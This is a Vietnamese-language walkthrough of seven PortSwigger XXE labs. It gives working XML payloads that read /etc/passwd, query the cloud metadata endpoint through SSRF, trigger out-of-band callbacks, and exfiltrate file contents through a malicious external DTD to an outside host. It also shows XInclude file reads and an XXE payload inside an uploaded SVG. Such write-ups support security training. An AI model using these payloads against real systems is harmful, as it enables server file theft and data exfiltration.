# XML External Entity (XXE) Injection

---

## 1. Exploiting XXE Using External Entities to Retrieve Files

* **Lab URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files

Khi trình phân tích XML cho phép định nghĩa thực thể bên ngoài (`SYSTEM`), có thể đọc tệp cục bộ trên máy chủ thông qua tham chiếu thực thể:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE book [
    <!ENTITY title SYSTEM "/etc/passwd">
]>
<stockCheck>
    <productId>&title;</productId>
    <storeId>1</storeId>
</stockCheck>
```

![image1](./images/image1.png)

![image2](./images/image2.png)

---

## 2. Exploiting XXE to Perform SSRF Attacks

* **Lab URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf

Khai báo external entity trỏ tới URL nội bộ hoặc metadata endpoint (ví dụ `http://169.254.169.254/`) để thực hiện yêu cầu phía máy chủ (SSRF) và duyệt các đường dẫn lấy thông tin nhạy cảm:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE book [
    <!ENTITY title SYSTEM "[http://169.254.169.254/](http://169.254.169.254/)">
]>
<stockCheck>
    <productId>&title;</productId>
    <storeId>1</storeId>
</stockCheck>
```

![image3](./images/image3.png)

![image4](./images/image4.png)

![image5](./images/image5.png)

![image6](./images/image6.png)

![image7](./images/image7.png)

![image8](./images/image8.png)

![image9](./images/image9.png)

---

## 3. Blind XXE with Out-of-Band Interaction

* **Lab URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction

Khi ứng dụng không hiển thị giá trị thực thể trong phản hồi, gửi yêu cầu ra tên miền ngoài (ví dụ Burp Collaborator / OAST) để xác nhận trình phân tích XML có thực thi kết nối ra ngoài hay không:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE book [
    <!ENTITY title SYSTEM "http://<COLLABORATOR_DOMAIN>">
]>
<stockCheck>
    <productId>&title;</productId>
    <storeId>1</storeId>
</stockCheck>
```

![image10](./images/image10.png)

---

## 4. Blind XXE with Out-of-Band Interaction via XML Parameter Entities

* **Lab URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities

Khi thực thể thông thường bị chặn nhưng XML parameter entity (khai báo với `%`, gọi bằng `%ten;`) vẫn được xử lý trong `DOCTYPE`, có thể dùng parameter entity để kích hoạt tương tác OOB:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
    <!ENTITY % xxe SYSTEM "http://<COLLABORATOR_DOMAIN>">
    %xxe;
]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

![image11](./images/image11.png)

![image12](./images/image12.png)

![image13](./images/image13.png)

---

## 5. Exploiting Blind XXE to Exfiltrate Data Using a Malicious External DTD

* **Lab URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration

Khi cần trích xuất dữ liệu từ blind XXE, lưu một tệp DTD bên ngoài (ví dụ trên exploit server) để khai báo động thực thể gửi dữ liệu ra ngoài qua tham số truy vấn hoặc kích hoạt thông báo lỗi chứa nội dung tệp:

### Ví dụ DTD trích xuất qua HTTP/OOB
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<COLLABORATOR_DOMAIN>/?x=%file;'>">
%eval;
%exfil;
```

### Ví dụ DTD gây lỗi chứa nội dung tệp
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

### Payload XML gọi DTD bên ngoài
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
    <!ENTITY % xxe SYSTEM "https://<EXPLOIT_SERVER_URL>/exploit">
    %xxe;
]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

![image14](./images/image14.png)

![image15](./images/image15.png)

![image16](./images/image16.png)

![image17](./images/image17.png)

![image18](./images/image18.png)

![image19](./images/image19.png)

![image20](./images/image20.png)

![image21](./images/image21.png)

![image22](./images/image22.png)

![image23](./images/image23.png)

![image24](./images/image24.png)

![image25](./images/image25.png)

![image26](./images/image26.png)

![image27](./images/image27.png)

![image28](./images/image28.png)

---

## 6. Exploiting XInclude to Retrieve Files

* **Lab URL:** https://portswigger.net/web-security/xxe/lab-xinclude-attack

Khi đầu vào được nhúng vào tài liệu XML phía máy chủ và không thể tự khai báo `<!DOCTYPE>`, dùng namespace XInclude (`xmlns:xi="http://www.w3.org/2001/XInclude"`) để đọc tệp:

```xml
<foo xmlns:xi="[http://www.w3.org/2001/XInclude](http://www.w3.org/2001/XInclude)"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

![image29](./images/image29.png)

---

## 7. Exploiting XXE via Image File Upload

* **Lab URL:** https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload

Định dạng ảnh SVG là XML nên nếu thư viện xử lý ảnh (ví dụ Apache Batik) bật external entity, có thể nhúng `<!DOCTYPE>` và external entity vào tệp SVG tải lên để đọc tệp như `/etc/hostname`:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
    <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg width="128px" height="128px" xmlns="[http://www.w3.org/2000/svg](http://www.w3.org/2000/svg)" xmlns:xlink="[http://www.w3.org/1999/xlink](http://www.w3.org/1999/xlink)" version="1.1">
    <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

![image30](./images/image30.png)

![image31](./images/image31.png)

![image32](./images/image32.png)

![image33](./images/image33.png)

![image34](./images/image34.png)

![image35](./images/image35.png)
